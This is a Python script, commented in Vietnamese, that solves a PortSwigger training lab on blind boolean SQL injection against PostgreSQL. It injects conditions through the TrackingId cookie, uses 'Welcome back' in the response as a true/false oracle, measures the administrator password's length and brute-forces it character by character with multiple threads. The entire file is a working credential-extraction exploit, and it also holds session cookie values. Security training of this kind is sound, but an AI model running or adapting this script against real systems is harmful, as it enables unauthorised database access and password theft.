#!/usr/bin/env python3
"""Solver for PortSwigger lab:
   'Blind SQL injection with conditional responses' (PostgreSQL, boolean/content-based).

   Oracle: the string "Welcome back" appears in the response body
           only when the injected SQL condition is TRUE.
"""
import concurrent.futures
import string
import sys

import requests

# ---- Config ---------------------------------------------------------------
HOST = "0a4d0087032a8b98870a60e600410080.web-security-academy.net"   # <-- phien lab cua ban
BASE_URL = f"https://{HOST}/"
SESSION_COOKIE = "7AzYrP417eulo3y3VYDGxFTWWnO4geYl"                   # gia tri cookie session hien tai
TRACKING_PREFIX = "8hNOf8ySFonTosBP"                  # gia tri TrackingId goc

MAX_PASSWORD_LEN = 25                          # mat khau lab la 20 ky tu; do them mot it
# Charset cho mat khau: chu thuong + so
CHARSET = string.ascii_lowercase + string.digits
TRUE_MARKER = "Welcome back"                   # dau hieu dieu kien TRUE
THREADS = 12
# ---------------------------------------------------------------------------


def build_cookie(payload: str) -> str:
    tracking = f"{TRACKING_PREFIX}{payload}"
    return f"TrackingId={tracking}; session={SESSION_COOKIE}"


def condition_true(sql_condition: str) -> bool:
    """Tra ve True neu dieu kien SQL la TRUE (xuat hien 'Welcome back')."""
    # PostgreSQL boolean injection: khong can ep loi, chi can AND <dieu kien>
    payload = f"' AND ({sql_condition})--"
    headers = {
        "Cookie": build_cookie(payload),
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
    }
    resp = requests.get(BASE_URL, headers=headers, timeout=20)
    return TRUE_MARKER in resp.text


def find_length() -> int:
    """Do do dai mat khau."""
    for n in range(1, MAX_PASSWORD_LEN + 1):
        cond = (
            "(SELECT LENGTH(password) FROM users "
            f"WHERE username='administrator')={n}"
        )
        if condition_true(cond):
            return n
    return 0


def find_char(position: int) -> str:
    """Brute force mot ky tu tai vi tri (1-based)."""
    for ch in CHARSET:
        safe = ch.replace("'", "''")
        cond = (
            "(SELECT SUBSTRING(password,"
            f"{position},1) FROM users "
            f"WHERE username='administrator')='{safe}'"
        )
        if condition_true(cond):
            return ch
    return "?"


def sanity_check() -> None:
    """Xac nhan oracle hoat dong: 1=1 (TRUE) va 1=2 (FALSE)."""
    t = condition_true("1=1")
    f = condition_true("1=2")
    print(f"[*] Sanity check -> 1=1:{t}  1=2:{f}")
    if not (t and not f):
        print("[!] Oracle khong on. Kiem tra lai HOST / session / TrackingId / TRUE_MARKER.")
        sys.exit(1)


def main() -> None:
    sanity_check()

    print("[*] Dang do do dai mat khau...")
    length = find_length()
    if not length:
        print("[!] Khong xac dinh duoc do dai. Kiem tra lai cookie/session.")
        sys.exit(1)
    print(f"[+] Do dai mat khau: {length}")

    password = [""] * length
    print("[*] Dang brute force tung ky tu...")

    with concurrent.futures.ThreadPoolExecutor(max_workers=THREADS) as pool:
        futures = {pool.submit(find_char, i + 1): i for i in range(length)}
        for fut in concurrent.futures.as_completed(futures):
            idx = futures[fut]
            ch = fut.result()
            password[idx] = ch
            print(f"    [{idx + 1:02d}] = {ch!r}   -> {''.join(password)}")

    print("\n[+] Mat khau administrator:", "".join(password))


if __name__ == "__main__":
    main()
